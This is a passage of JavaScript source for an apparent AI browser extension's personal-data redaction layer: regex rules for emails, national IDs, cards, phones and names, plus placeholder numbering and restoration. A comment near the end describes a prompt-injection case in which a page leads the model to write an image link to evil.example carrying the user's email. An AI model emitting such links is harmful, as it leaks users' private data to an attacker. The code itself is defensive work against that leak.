  [/(?<![\p{L}\p{N}._%+-])[\p{L}\p{N}._%+-]+@[\p{L}\p{N}.-]+\.\p{L}{2,}/gu, "[EMAIL]"],

  // --- crypto addresses ---
  // ETH/ERC-20 ("0x" + 40 hex) is distinctive enough on its own. Bitcoin
  // bech32 ("bc1...") likewise; legacy base58 uses the exact wallet alphabet
  // (no 0, O, I, l) and a 26-40 char window - a looser shape would eat
  // ordinary passwords and product keys.
  [/(?<![\w.])0x[a-fA-F0-9]{40}(?![\w.])/g, "[CRYPTO_ADDRESS]"],
  [/(?<![\w.])bc1[a-z0-9]{11,71}(?![\w])/g, "[CRYPTO_ADDRESS]"],
  [/(?<![\w.])[13][a-km-zA-HJ-NP-Z1-9]{25,39}(?![\w])/g, "[CRYPTO_ADDRESS]"],

  // --- government / financial ids ---
  [/(?<![\d])[1-9]\d{5}(?:19|20)\d{2}(?:0[1-9]|1[0-2])(?:0[1-9]|[12]\d|3[01])\d{3}[\dXx](?![\d])/g, "[ID_NUMBER]"],
  // Legacy (pre-2000) 15-digit resident ID: 6 region + YYMMDD + 3 sequence.
  // No checksum exists, so month/day shape only; without this rule ~90% of
  // these leaked in plaintext and ~10% passed the card rule's Luhn and were
  // mislabeled [CREDIT_CARD] (round-17 #13). Placed before the card rule.
  [/(?<![\d])[1-9]\d{5}\d{2}(?:0[1-9]|1[0-2])(?:0[1-9]|[12]\d|3[01])\d{3}(?![\d])/g, "[ID_NUMBER]"],
  // French NIR (INSEE): 15 digits, sex 1/2, month 01-12/20/62/63, key = 97 - body mod 97.
  [/(?<![\d.])(?:[12]\d{14})(?!\d)/g, (m) => (nirValid(m) ? "[ID_NUMBER]" : m)],
  // UK National Insurance number: no checksum exists, so only the canonical
  // spaced written form (two letters, six digits, A-D suffix, restricted
  // letter sets) is matched - the solid form is too false-positive-prone.
  [/(?<![A-Za-z])[A-CEGHJ-PR-TW-Z][A-CEGHJ-NPR-TW-Z] \d{2} \d{2} \d{2} [A-D](?![A-Za-z0-9])/g, "[ID_NUMBER]"],
  // Taiwan national ID: regional letter + 9 digits + weighted checksum.
  [/(?<![A-Za-z0-9])[A-Z]\d{9}(?![A-Za-z0-9])/g, (m) => (twIdValid(m) ? "[ID_NUMBER]" : m)],
  // Spanish DNI (8 digits + letter) / NIE (X/Y/Z + 7 digits + letter), letter = number % 23.
  [/(?<![A-Za-z0-9])(?:[XYZ]\d{7}|\d{8})[- ]?[A-HJ-NP-TV-Za-hj-np-tv-z](?![A-Za-z0-9])/g, (m) => {
    const body = m.slice(0, -1).replace(/[- ]/g, "");
    return dniValid(body, m.at(-1)) && /\d{8}|[XYZ]\d{7}/.test(body) ? "[ID_NUMBER]" : m;
  }],
  // US SSN, dashed or space-grouped ("123-45-6789", "123 45 6789"). The SOLID
  // form is redacted only behind a cue ("SSN: 123456789", "Social Security
  // Number: ...") - an uncued solid 9-digit run is an order or reference
  // number far more often than an SSN, and it is exactly the SIN rule's shape.
  [/\b(?!000|666|9\d\d)\d{3}[- ](?!00)\d{2}[- ](?!0000)\d{4}\b/g, "[SSN]"],
  [/\b(?:SSN|social security(?: number)?)\s*[:：#-]?\s*(?!000|666|9\d\d)\d{3}(?!00)\d{2}(?!0000)\d{4}\b/gi, "[SSN]"],
  [/\b[A-Z]{2}\d{2}[ ]?(?:[A-Z0-9]{4}[ ]?){2,7}[A-Z0-9]{1,4}\b/g, (m) => (m.replace(/\s/g, "").length >= 15 ? "[IBAN]" : m)],
  // International numbers in the "00" dial-out form ("0049 171 1234567",
  // solid or grouped; the "+" form is the separate rule below). BEFORE the
  // card rule: the solid form has 11-15 digits and ~10% of those pass Luhn,
  // which would mislabel them as cards.
  [/(?<![\w+])00[1-9]\d{1,2}(?:[ -]?\d){7,10}(?!\d)/g, "[PHONE]"],
  // South Korean resident registration number ("900101-1234567"): a valid
  // birth date, a separator, then a century/gender digit 1-4 and six more.
  // Also before the card rule (13 digits, ~10% pass Luhn); the date and
  // gender checks keep ordinary date-prefixed numbers out.
  [/(?<![\d])\d{2}(?:0[1-9]|1[0-2])(?:0[1-9]|[12]\d|3[01])[- ][1-4]\d{6}(?!\d)/g, "[ID_NUMBER]"],
  // credit / debit cards: 13-19 digits, optional space/dash separators, Luhn-checked.
  // Runs BEFORE the 12-digit Aadhaar / My Number rules below: those shapes also
  // match the FIRST 12 digits of a grouped card ("4539 1488 0343" of
  // "4539 1488 0343 6467" passed the My Number check), which used to cut a
  // valid card into "[ID_NUMBER] + last 4" before the card rule ever saw it.
  // The ID rules themselves are unaffected - they are exactly 12 digits and the
  // card rule requires 13-19, so only genuine card-length runs reclassify.
  [/(?<![\w.])\d(?:[ -]?\d){12,18}(?![\w])/g, (m, offset, whole) => {
    // Digits directly after a "/" are a URL path segment ("/status/1580..."),
    // not a card - about 10% of random 13-19 digit numbers pass Luhn.
    if (offset > 0 && whole[offset - 1] === "/") return m;
    const d = m.replace(/[ -]/g, "");
    return d.length >= 13 && d.length <= 19 && luhnValid(d) ? "[CREDIT_CARD]" : m;
  }],
  // Indian Aadhaar: 12 digits (never starting 0/1), Verhoeff-checked. After the
  // card rule (see there): the shape also matches a grouped card's prefix.
  [/(?<![\w.])[2-9]\d{3}(?:[ -]?\d{4}){2}(?!\w)/g, (m) => (verhoeffValid(m.replace(/[ -]/g, "")) ? "[ID_NUMBER]" : m)],
  // Japanese My Number: 12 digits + official check digit (solid or 4-4-4).
  // After the card rule (see there), for the same prefix-match reason.
  [/(?<![\w.])(?:\d{4}[ -]?){2}\d{4}(?!\w)/g, (m) => (myNumberValid(m.replace(/[ -]/g, "")) ? "[ID_NUMBER]" : m)],
  // Passport number, only behind a cue ("Passport No. E12345678", "护照号
  // E12345678"): the shapes vary by country, so an uncued alphanumeric run
  // would over-mask ordinary reference codes.
  [/((?:\bpassport\s*(?:no\.?|number|#)?|护照号码|护照号)\s*[:：#]?\s*)([A-Z]{1,2}\d{6,9}\b)/gi, "$1[ID_NUMBER]"],
  [/((?:cvv|cvc|cid|security code|安全码)\s*[:=：#]?\s*)\d{3,4}\b/gi, "$1[CVV]"],
  // Canadian Business Number with its GST/HST program account ("123456789 RT0001").
  // Must run before the SIN rule so the 9-digit part is not handled on its own.
  [/(?<![\w.])\d{9}\s?RT\d{4}(?!\w)/gi, "[BUSINESS_NUMBER]"],
  
  // --- phone numbers (specific formats only, to avoid eating dates/ids) ---
  // With a cue word ("Phone:", "mobile", "call me at", "电话") any grouping of 9-15 digits.
  [CUED_PHONE_RE, redactCuedPhone],
  // North American with a country code, solid or grouped: +14155550132, 1-415-555-0132.
  [/(?<![\w.+])\+?1[ .-]?\(?[2-9]\d{2}\)?[ .-]?[2-9]\d{2}[ .-]?\d{4}(?![\d])/g, "[PHONE]"],
  // UK national format: 07911 123456, 07911123456, 020 7946 0958, 0121 496 0123, 01632 960123.
  [/(?<![\w.])0?7\d{3}[ -]?\d{6}(?![\d])/g, (m) => (m.startsWith("0") || /^7\d{3}[ -]/.test(m) ? "[PHONE]" : m)],
  [/(?<![\w.])\(?0[1-3]\d{1,3}\)?[ -]\d{3,4}[ -]\d{3,4}(?![\d])/g, "[PHONE]"],
  [/(?<![\w.])0\d{4}[ -]\d{6}(?![\d])/g, "[PHONE]"],
  [/(?<![\d])(?:\+?86[ -]?)?1[3-9]\d[ -]?\d{4}[ -]?\d{4}(?![\d])/g, "[PHONE]"],
  [/(?<![\d])0\d{2,3}[ -]\d{7,8}(?![\d])/g, "[PHONE]"],
  [/(?<![\w])\+\d{1,3}[ .-]?\(?\d{1,4}\)?(?:[ .-]?\d{2,4}){2,4}(?![\d])/g, "[PHONE]"],
  [/(?<![\d])\(?\d{3}\)?[ .-]\d{3}[ .-]\d{4}(?![\d])/g, "[PHONE]"],
  // French (06 12 34 56 78), Japanese (090-1234-5678), Taiwanese
  // (0912-345-678) and Spanish (612 345 678) mobile/landline shapes - the
  // UI's six languages. These run before the SIN rule (see below), so a
  // Spanish mobile is a [PHONE], not a [SIN].
  [/(?<![\w.])0[1-9](?:[ .-]\d{2}){4}(?!\d)/g, "[PHONE]"],
  // Japanese landline (03-1234-5678, 06 1234 5678, solid 0312345678): the two
  // 2-digit area codes 03/06, then 4+4 (10 digits total). Overlaps with the UK
  // and other shapes are harmless - everything matching a phone shape becomes
  // [PHONE].
  [/(?<![\w.])0[36][ -]?\d{4}[ -]?\d{4}(?!\d)/g, "[PHONE]"],
  [/(?<![\w.])0[789]0[- ]?\d{4}[- ]?\d{4}(?!\d)/g, "[PHONE]"],
  [/(?<![\w.])09\d{2}[- ]?\d{3}[- ]?\d{3}(?!\d)/g, "[PHONE]"],
  [/(?<![\w.])[67]\d{2}[- ]?\d{3}[- ]?\d{3}(?!\d)/g, "[PHONE]"],
  // A bare 10-digit North American number (4155550132).
  [/(?<![\w.\-/:#$,])[2-9][0-8]\d[2-9]\d{6}(?![\w]|[.,]\d)/g, redactBareNanp],
  // Canadian SIN: 9 digits, solid or grouped 3-3-3 with one space/hyphen
  // between groups, Luhn-checked so ordinary 9-digit numbers stay. (046 454
  // 286 is a valid SIN, so the first digit is deliberately not limited.)
  // Runs AFTER the phone rules: a Spanish mobile (640 123 456) has the same
  // shape and must be a [PHONE], not a [SIN]. Digits directly after a "/" are
  // a URL path segment, not a SIN.
  [/(?<![\w.])\d{3}([ \xa0-]?)\d{3}\1\d{3}(?!\w|\.\d)/g, (m, sep, offset, whole) => {
    if (offset > 0 && whole[offset - 1] === "/") return m;
    // The grouped 3-3-3 form is how a SIN is written. A SOLID 9-digit run that
    // passes Luhn is ~10% of all solid 9-digit runs (order and reference
    // numbers), so it only redacts behind a cue ("SIN: 046454286"). (The
    // parameter names used to be wrong - with the capture group the second
    // argument IS the separator, so the URL guard above never fired.)
    if (!sep && !/\b(?:sin|social insurance(?: number)?)\s*[:：#]?\s*$/i.test(whole.slice(Math.max(0, offset - 40), offset))) return m;
    return luhnValid(m.replace(/\D/g, "")) ? "[SIN]" : m;
  }],

  // --- network ---
  [IPV6_CANDIDATE_RE, redactIPv6],
  [/(?<![\w:-])(?:[0-9A-Fa-f]{2}[:-]){5}[0-9A-Fa-f]{2}(?![\w:-])/g, "[MAC_ADDRESS]"],
  [/(?<![\w.])(?=[0-9a-f.]*[a-f])[0-9a-f]{4}\.[0-9a-f]{4}\.[0-9a-f]{4}(?![\w.])/gi, "[MAC_ADDRESS]"],
  // "Version 1.2.3.4" / "v2.0.1.5" look like IPv4 addresses but are not.
  [/(?<![\d.])(?:(?:25[0-5]|2[0-4]\d|1?\d?\d)\.){3}(?:25[0-5]|2[0-4]\d|1?\d?\d)(?![\d.])/g, (m, offset, whole) => (/(?:\bversion|\bver\.?|\bv|版本|\brelease|\bbuild)\s*:?\s*$/i.test(whole.slice(Math.max(0, offset - 14), offset)) ? m : "[IP_ADDRESS]")],

  // --- personal details ---
  // Runs before the name rules: "Name: John Smith Date of birth: ..." would
  // otherwise have "Date" swallowed as part of the name, hiding the label.
  [new RegExp(`(${DOB_LABEL}\\s*(?:[:=：]\\s*)?)(?:${DOB_DATE})(?!\\d)`, "gi"), "$1[DATE_OF_BIRTH]"],
  // Canadian postal code (A1A 1A1). Real codes never start with D F I O Q U W Z
  // and never use D F I O Q U in the other two letter slots.
  [/(?<![A-Za-z0-9])[ABCEGHJ-NPRSTVXY]\d[ABCEGHJ-NPRSTV-Z][ -]?\d[ABCEGHJ-NPRSTV-Z]\d(?![A-Za-z0-9])/gi, "[POSTAL_CODE]"],

  // --- street addresses ---
  [US_ADDRESS_RE, "[ADDRESS]"],
  [CN_ADDRESS_RE, "[ADDRESS]", (s) => CN_ADDRESS_GUARD_RE.test(s)],
  // UK postcodes (SW1A 2AA, M1 1AE, EC1A1BB).
  [/(?<![A-Za-z0-9])[A-Z]{1,2}\d[A-Z\d]?\s?\d[A-Z]{2}(?![A-Za-z0-9])/g, "[POSTAL_CODE]"],

  // --- names (only with a clear cue) ---
  // "John Smith <john@x.com>" - but not "Please Contact Support Team <help@x.com>".
  [new RegExp(`("?)(${NAME_SEQ})("?)(\\s*<\\[EMAIL(?:#\\d+)?\\]>)`, "gu"), (m, q1, seq, q2, tail) => {
    const parts = splitNameSeq(seq);
    return parts ? `${q1}${parts.lead.length ? `${parts.lead.join(" ")} ` : ""}[NAME]${q2}${tail}` : m;
  }],
  // Case-sensitive on purpose: with an "i" flag [A-Z] matches any letter, so
  // "this is very important" used to become "this is [NAME] ...". "this is" was
  // dropped altogether (far too common in ordinary prose).
  [new RegExp(`((?:\\b[Mm]y name is|\\bI am called|\\bI'm called|\\bI’m called|\\b[Jj]e m['’]appelle|\\b[Mm]on nom est|\\b[Mm]e llamo|\\b[Mm]i nombre es)\\s+)${NAME_SEQ}`, "gu"), "$1[NAME]"],
  [new RegExp(`(\\b(?:[Ff][Uu][Ll][Ll][ _-]?[Nn][Aa][Mm][Ee]|[Ff][Ii][Rr][Ss][Tt][ _-]?[Nn][Aa][Mm][Ee]|[Ll][Aa][Ss][Tt][ _-]?[Nn][Aa][Mm][Ee]|[Ss][Uu][Rr][Nn][Aa][Mm][Ee]|[Nn][Aa][Mm][Ee]|[Cc][Oo][Nn][Tt][Aa][Cc][Tt]|[Cc][Uu][Ss][Tt][Oo][Mm][Ee][Rr]|[Cc][Ll][Ii][Ee][Nn][Tt]|[Pp][Aa][Tt][Ii][Ee][Nn][Tt]|[Cc][Aa][Rr][Dd][Hh][Oo][Ll][Dd][Ee][Rr]|[Rr][Ee][Cc][Ii][Pp][Ii][Ee][Nn][Tt]|[Ss][Ee][Nn][Dd][Ee][Rr]|[Aa][Uu][Tt][Hh][Oo][Rr]|[Aa][Pp][Pp][Ll][Ii][Cc][Aa][Nn][Tt]|[Ee][Mm][Pp][Ll][Oo][Yy][Ee][Ee])\\s*[:=]\\s*)(${NAME_SEQ})`, "gu"), (m, head, seq, offset, whole) => (
    splitNameSeq(seq) && !NON_PERSON_LABEL_RE.test(whole.slice(Math.max(0, offset - NON_PERSON_LABEL_WINDOW), offset)) && !isCodeValue(head, seq, whole, offset + m.length) ? `${head}[NAME]` : m
  )],
  [new RegExp(`(\\b(?:[Nn]om|[Pp]rénom|[Nn]ombre|[Aa]pellidos?|[Cc]ontacto|[Dd]estinataire|[Dd]estinatario|[Rr]emitente|[Ee]xpéditeur)\\s*[:=]\\s*)(${NAME_SEQ})`, "gu"), (m, head, seq, offset, whole) => (
    splitNameSeq(seq) && !isCodeValue(head, seq, whole, offset + m.length) ? `${head}[NAME]` : m
  )],
  [new RegExp(`((?:氏名|名前|お名前|ご担当者|担当者)\\s*[:：]\\s*)([\\p{Script=Han}\\p{Script=Hiragana}\\p{Script=Katakana}ー々]{2,8}|${NAME_SEQ})`, "gu"), (m, head, value) => (
    JAPANESE_VALUE_RE.test(value) || splitNameSeq(value) ? `${head}[NAME]` : m
  )],
  [new RegExp(`(\\b(?:Dear|Hi|Hello|Hey|Regards,|Sincerely,|Best,|Thanks,|Cheers,)\\s+)(${NAME_SEQ_SHORT})`, "gu"), (m, cue, name) => (isGenericTarget(name.split(/\s+/)[0]) ? m : `${cue}[NAME]`)],
  [new RegExp(`(\\b(?:Mr|Mrs|Ms|Miss|Dr|Prof)\\.?\\s+)(${NAME_SEQ})`, "gu"), (m, title, name) => (
    TITLE_BRAND_WORDS.has(name.split(/\s+/)[0].toLowerCase()) ? m : `${title}[NAME]`
  )],
  // The whole run is read (up to 40 characters) so that an organisation can be
  // told from a name; for anything else exactly the first CN_NAME_MAX characters
  // are replaced, as before. A LATIN value after the same labels
  // ("联系人：Zhang San") is a name too - the English label rule needs an English
  // label word, so a transliterated name went out verbatim; the same
  // splitNameSeq person test applies (generic roles, organization suffixes stay).
  // And a run that is a SENTENCE about a person ("客户：张三任职于华为公司") is
  // redacted even though it ends in an organization word: CN_PROSE_RE carries the
  // markers that give the sentence away (CN_ORG_RE alone exempted it whole).
  [new RegExp(`((?:姓名|名字|联系人|收件人|寄件人|持卡人|客户|申请人|患者|用户名)\\s*[:：]\\s*)([一-龥·]{2,40}|${NAME_SEQ})`, "gu"), (m, head, run) => {
    if (!CJK_VALUE_START_RE.test(run)) return splitNameSeq(run) ? `${head}[NAME]` : m;
    if (CN_ORG_RE.test(run) && !CN_PROSE_RE.test(run)) return m;
    return `${head}[NAME]${run.slice(CN_NAME_MAX)}`;
  }],
  [/((?:我叫|我的名字是|本人)\s*)[一-龥·]{2,4}/g, "$1[NAME]"],
  [new RegExp(`[${CN_SURNAMES}][一-龥]?(?=先生|女士|小姐)`, "g"), "[NAME]"],
  [new RegExp(`[${CN_SURNAMES}](?=老师|经理|总监|医生|教授|博士)`, "g"), "[NAME]"],
];

// ---------- numbered placeholders + local mapping ----------
//
// Within one request every distinct value gets its own numbered placeholder
// ([EMAIL#1], [EMAIL#2], [PHONE#1] ...), the same value always gets the same one,
// and the mapping lives in memory in this session object. It never goes to a
// provider or to Tavily; the only place it is sent is the extension's own side
// panel (over the runtime port), which uses it to show the user their own values
// again (see restoreInHtmlText / restoreWithMap), so a translation or summary
// shows the user's own email address, not "[EMAIL#1]".
export function createRedactionSession() {
  // reserved: numbers already used by literal placeholder-shaped text in the
  // source, so a generated placeholder never reuses one and the restorer can
  // leave the literal token untouched.
  return { byKey: new Map(), byPlaceholder: new Map(), counters: new Map(), reserved: new Map() };
}

function reserveNumber(session, type, number) {
  let reserved = session.reserved.get(type);
  if (!reserved) {
    reserved = new Set();
    session.reserved.set(type, reserved);
  }
  reserved.add(number);
}

function reservePlaceholders(text, session) {
  if (!session || typeof text !== "string" || !text.includes("[")) return;
  for (const match of text.matchAll(PLACEHOLDER_RE)) {
    reserveNumber(session, match[1], Number(match[2]));
  }
}

function placeholderFor(session, type, original) {
  const key = `${type}\u0000${original}`;
  let ph = session.byKey.get(key);
  if (!ph) {
    let n = (session.counters.get(type) || 0) + 1;
    const reserved = session.reserved.get(type);
    while (reserved?.has(n)) n++;
    session.counters.set(type, n);
    ph = `[${type}#${n}]`;
    session.byKey.set(key, ph);
    session.byPlaceholder.set(ph, original);
  }
  return ph;
}

// Expands "$1[NAME]$3" style replacement strings the same way String.replace does.
function expandReplacement(rep, args) {
  return rep.replace(/\$(\d)/g, (_, n) => args[Number(n)] ?? "");
}

// `full` was replaced by `replaced`; give the placeholder that appeared in its
// place a number and remember what it stands for. `origFull` is the text the
// user actually typed at that spot when `full` is its ASCII-folded shadow (see
// foldFullWidth): the value that is remembered, and later shown back, is the
// typed one. It always has the same length as `full`.
function numberPlaceholder(full, replaced, session, origFull = full) {
  if (full === replaced) return replaced;
  let p = 0;
  const max = Math.min(full.length, replaced.length);
  while (p < max && full[p] === replaced[p]) p++;
  let s = 0;
  while (s < max - p && full[full.length - 1 - s] === replaced[replaced.length - 1 - s]) s++;
  // The maximal common prefix/suffix can eat into the placeholder itself:
  // "Cookie:[9" -> "Cookie:[COOKIE]" shares the source's literal "[" with the
  // replacement's "[", so the prefix cut leaves "COOKIE]" and the plain,
  // UNNUMBERED "[COOKIE]" went out unrestorable. Locate the replacement's
  // placeholder token directly (the LAST "[" at or before the prefix cut and
  // the FIRST "]" after it) and require it to sit inside the common
  // prefix/suffix window.
  const open = replaced.lastIndexOf("[", p);
  const close = open >= 0 ? replaced.indexOf("]", open) : -1;
  if (
    open >= 0 && close >= 0 &&
    replaced.length - 1 - close <= s &&
    /^\[[A-Z_]+\]$/.test(replaced.slice(open, close + 1))
  ) {
    const originalPart = origFull.slice(open, full.length - (replaced.length - 1 - close));
    if (originalPart) {
      const type = /^\[([A-Z_]+)\]$/.exec(replaced.slice(open, close + 1))[1];
      return replaced.slice(0, open) + placeholderFor(session, type, originalPart) + replaced.slice(close + 1);
    }
  }
  return replaced; // unusual shape: keep the plain placeholder
}

// ---------- full-width forms ----------
//
// Every rule above is written for ASCII digits and punctuation, so a value typed
// in full-width form - "０９０－１２３４－５６７８", a card number grouped with
// ideographic spaces (U+3000), "１１０１０５１９４９１２３１００２Ｘ",
// "ｊａｎｅ＠ｅｘａｍｐｌｅ．ｃｏｍ" - matched nothing and went out in plain text
// (Japanese and Chinese input methods produce these routinely). Matching
// therefore runs on a SHADOW copy of the text in which these characters are
// folded to their ASCII counterparts. The fold is one UTF-16 unit for one unit,
// so a match offset in the shadow is the same offset in the real text:
// placeholders are spliced into the REAL text, which keeps its own full-width
// punctuation everywhere outside the matched value, and a placeholder's mapping
// stores the value exactly as the user typed it, so the reply shows it back
// unchanged.
//
// Only digits, Latin letters and the separators that occur INSIDE numbers and
// addresses (－ ． ＋ ＠ and the ideographic space) are folded. Deliberately NOT
// folded: the full-width colon and slash, the underscore and CJK punctuation
// such as ，。（）？！. Several lookbehinds refuse a match right after an ASCII
// ":" - (?<![\w:-]) for a MAC address, (?<![\w:.]) for IPv6, a bare phone
// number's - and a Chinese or Japanese label is usually followed by exactly that
// colon ("MAC地址：00:1A:2B:3C:4D:5E"): folding it would hide values that are
// redacted today. The bare secret value likewise stops at CJK punctuation on
// purpose. Text whose only full-width characters are those - ordinary Chinese
// prose - never takes the shadow path at all.
const FULLWIDTH_CHARS = "[\\uFF10-\\uFF19\\uFF21-\\uFF3A\\uFF41-\\uFF5A\\uFF0B\\uFF0D\\uFF0E\\uFF20\\u3000]";
const FULLWIDTH_TEST_RE = new RegExp(FULLWIDTH_CHARS);
const FULLWIDTH_FOLD_RE = new RegExp(FULLWIDTH_CHARS, "g");
const PLACEHOLDER_TOKEN_RE = /\[[A-Z_]+(?:#\d+)?\]/g;
function foldFullWidth(text) {
  return text.replace(FULLWIDTH_FOLD_RE, (c) => (c.charCodeAt(0) === 0x3000 ? " " : String.fromCharCode(c.charCodeAt(0) - 0xFEE0)));
}

// URLs carry personal data percent-encoded ("?email=john%40example.com",
// "name=John%20Smith", "mailto:a%40b.com"): the rules never see an "@" or a space
// there. A candidate URL that holds an escape is decoded and run through the same
// rules (the `depth` argument of redactSensitive keeps that from recursing). It
// replaces the original only when something was redacted, so a URL without
// personal data keeps its exact spelling. The links the page reader hands over
// are absolute http(s) and mailto: URLs (content.js), which is what is matched.
// The candidate is a plain non-whitespace run (linear). Escapes are decoded run
// by run, so a stray "%" or an invalid byte sequence next to a valid escape does
// not stop the valid one from being read.
const PCT_URL_CANDIDATE_RE = /(?:https?:\/\/|mailto:)(?:[^\s()<>[\]]|\([^\s()<>[\]]*\))+/gi;
const PCT_RUN_RE = /(?:%[0-9A-Fa-f]{2})+/g;
// Percent-encoded whitespace or query/fragment delimiters inside a query secret
// value would split or truncate the secret after decoding.
const PCT_PRE_REDACT_RE = /%(?:0[9aAdD]|20|23|26|3[bB])/;
const URL_QUERY_PARAM_RE = /([?&])([^=&#\[\]\s]+)=([^&#\[\]\s]+)/g;
const SECRET_PARAM_NAME_RE = /^(?:[\w-]*?(?:api[_-]?key|token|sig|signature|secret|password|pwd|credential)|key|auth)$/i;
function decodePercentRuns(url) {
  return url.replace(PCT_RUN_RE, (run) => {
    try { return decodeURIComponent(run); } catch { return run; }
  });
}
function preRedactPercentQuerySecrets(url, session) {
  return url.replace(URL_QUERY_PARAM_RE, (m, sep, rawKey, rawVal) => {
    if (!PCT_PRE_REDACT_RE.test(rawVal)) return m;
    if (rawVal.includes("[") && /\[[A-Z_]+#\d+\]/.test(rawVal)) return m;
    const decodedKey = rawKey.includes("%") ? decodePercentRuns(rawKey) : rawKey;
    if (!SECRET_PARAM_NAME_RE.test(decodedKey)) return m;
    const rep = `${sep}${rawKey}=[SECRET]`;
    return session ? numberPlaceholder(m, rep, session) : rep;
  });
}
function redactPercentEncodedUrls(text, session) {
  return text.replace(PCT_URL_CANDIDATE_RE, (url) => {
    // Pre-redact query secrets whose value contains percent-encoded whitespace
    // or delimiters (& # ;), including when the parameter name itself is
    // percent-encoded (e.g. %74oken=...). Other parameters (e.g.
    // ?name=John%20Smith) decode first so multi-word rules match whole values.
    const preRedacted = preRedactPercentQuerySecrets(url, session);
    if (!preRedacted.includes("%")) return preRedacted;
    const decoded = decodePercentRuns(preRedacted);
    if (decoded === preRedacted) return preRedacted;
    let current = redactSensitive(decoded, session, 1);
    const changedPass1 = current !== decoded;
    // Check one more decode layer for double-encoded PII (e.g. %2540 -> %40 -> @)
    // whether or not pass 1 already redacted another part of the URL.
    if (/%[0-9A-Fa-f]{2}/.test(current)) {
      const preDecoded = preRedactPercentQuerySecrets(current, session);
      const decodedTwice = decodePercentRuns(preDecoded);
      const redactedTwice = redactSensitive(decodedTwice, session, 1);
      if (redactedTwice !== preDecoded && redactedTwice !== current) {
        return redactedTwice.replace(/\s/g, (ch) => encodeURIComponent(ch));
      }
      if (preDecoded !== current) {
        return preDecoded.replace(/\s/g, (ch) => encodeURIComponent(ch));
      }
    }
    if (changedPass1) {
      // Keep spaces/whitespace re-encoded in unredacted URL segments so a path
      // like /my%20page inside a Markdown link keeps valid link syntax.
      return current.replace(/\s/g, (ch) => encodeURIComponent(ch));
    }
    return preRedacted;
  });
}

// With a session, placeholders are numbered and remembered; without one the
// plain placeholders ([EMAIL]) are produced. `depth` is internal: 1 marks the
// decoded copy of a URL (see above), which is not decoded again.
export function redactSensitive(text, session = null, depth = 0) {
  if (typeof text !== "string" || !text) return text;
  // Reserve literal placeholder-shaped tokens BEFORE any rule runs, so a real
  // value never gets the same number as text such as "use [EMAIL#1] literally".
  reservePlaceholders(text, session);
  if (depth === 0 && text.includes("%")) text = redactPercentEncodedUrls(text, session);
  let out = text;
  // `shadow` mirrors `out` with full-width characters folded to ASCII (see
  // above); null for text that has none, which is matched exactly as it stands.
  let shadow = FULLWIDTH_TEST_RE.test(text) ? foldFullWidth(text) : null;
  for (const [re, rep, pre] of RULES) {
    // A cheap prefilter (the CN address rule) can skip a rule whose
    // expensive regex cannot possibly match the current text.
    if (pre && !pre(shadow ?? out)) continue;
    if (shadow === null) {
      if (!session) {
        out = out.replace(re, rep);
        continue;
      }
      out = out.replace(re, (...args) => {
        const full = args[0];
        const replaced = typeof rep === "function" ? rep(...args) : expandReplacement(rep, args);
        return typeof replaced === "string" ? numberPlaceholder(full, replaced, session) : replaced;
      });
      continue;
    }
    // Text with full-width characters: the rule matches the shadow, the result
    // is spliced into the real text at the same offsets.
    let nextOut = "";
    let nextShadow = "";
    let cursor = 0;
    let matched = false;
    shadow.replace(re, (...args) => {
      const full = args[0];
      const tail = args[args.length - 1];
      const offset = tail !== null && typeof tail === "object" ? args[args.length - 3] : args[args.length - 2];
      const produced = typeof rep === "function" ? rep(...args) : expandReplacement(rep, args);
      const replaced = typeof produced === "string" ? produced : String(produced);
      const origFull = out.slice(offset, offset + full.length);
      const numbered = session ? numberPlaceholder(full, replaced, session, origFull) : replaced;
      // What the rule kept at either end of the match (a label, a cue word, the
      // separator after it) comes back from the REAL text, full-width characters
      // intact; only the changed middle is new.
      let keepHead = 0;
      const max = Math.min(full.length, numbered.length);
      while (keepHead < max && full[keepHead] === numbered[keepHead]) keepHead++;
      let keepTail = 0;
      while (keepTail < max - keepHead && full[full.length - 1 - keepTail] === numbered[numbered.length - 1 - keepTail]) keepTail++;
      // A kept stretch must never end INSIDE a placeholder token: text that
      // merely shares a few characters with "[COOKIE#1]" would otherwise be
      // spliced in from the real text and corrupt the token.
      for (const token of numbered.matchAll(PLACEHOLDER_TOKEN_RE)) {
        const start = token.index;
        const end = start + token[0].length;
        if (keepHead > start && keepHead < end) keepHead = start;
        const tailStart = numbered.length - keepTail;
        if (tailStart > start && tailStart < end) keepTail = numbered.length - end;
      }
      matched = true;
      nextOut += out.slice(cursor, offset)
        + origFull.slice(0, keepHead)
        + numbered.slice(keepHead, numbered.length - keepTail)
        + origFull.slice(full.length - keepTail);
      nextShadow += shadow.slice(cursor, offset) + numbered;
      cursor = offset + full.length;
      return full;
    });
    if (matched) {
      out = nextOut + out.slice(cursor);
      shadow = nextShadow + shadow.slice(cursor);
    }
  }
  return out;
}

const PLACEHOLDER_RE = /\\?\[([A-Z_]+)#(\d+)\\?\]/g;

// Puts the real values back into text that contains this session's placeholders.
// Unknown placeholders are left as they are. Originals can themselves contain
// placeholders (a later rule saw an earlier one), so this repeats a few times.
export function restorePlaceholders(text, session) {
  if (typeof text !== "string" || !text || !session || !session.byPlaceholder.size) return text;
  let out = text;
  for (let i = 0; i < 3; i++) {
    const next = out.replace(PLACEHOLDER_RE, (m, type, n) => session.byPlaceholder.get(`[${type}#${n}]`) ?? m);
    if (next === out) break;
    out = next;
  }
  return out;
}

// Restores ONLY [NAME#n] placeholders. Used ONLY for a web search the user
// explicitly asked for - and for the claim they highlighted for a Fact Check:
// a search about a public figure is useless with the name blinded, while every
// other redaction stays in place. It must never be used for an automatic
// (implicit) lookup - the user did not ask for that search, so a name in their
// question is not theirs to be shared with the search service (background.js
// skips such a lookup instead) - nor for claims mined from the page text.
export function restoreNamePlaceholders(text, session) {
  if (typeof text !== "string" || !text || !session || !session.byPlaceholder.size || !text.includes("[NAME#")) return text;
  return text.replace(/\[NAME#\d+\]/g, (token) => session.byPlaceholder.get(token) ?? token);
}

// ---------------------------------------------------------------------------
// Restoring placeholders in what the USER SEES (done by the side panel).
//
// The worker no longer puts real values back into the streamed reply. It used
// to, before Markdown was parsed, so a page that talked the model into writing
// ![x](https://evil.example/?d=[EMAIL#1]) got a URL holding the real address,
// and the panel then offered to fetch / open exactly that URL. Now the reply
// travels with its placeholders, together with the placeholder -> value map
// (extension-internal, over the port), and the panel restores values only
//   - in TEXT (text nodes of the rendered reply, plain-text translations, the
//     copy button), never in a link target or an image URL;
//   - in an image's alt text (display text, not an address).
// A URL that holds a placeholder keeps it literally, so nothing private can
// leave through a click.
// ---------------------------------------------------------------------------

const PLACEHOLDER_KEY_RE = /^\[([A-Z_]+)#(\d+)\]$/;
const MAX_PII_MAP_ENTRIES = 1000;
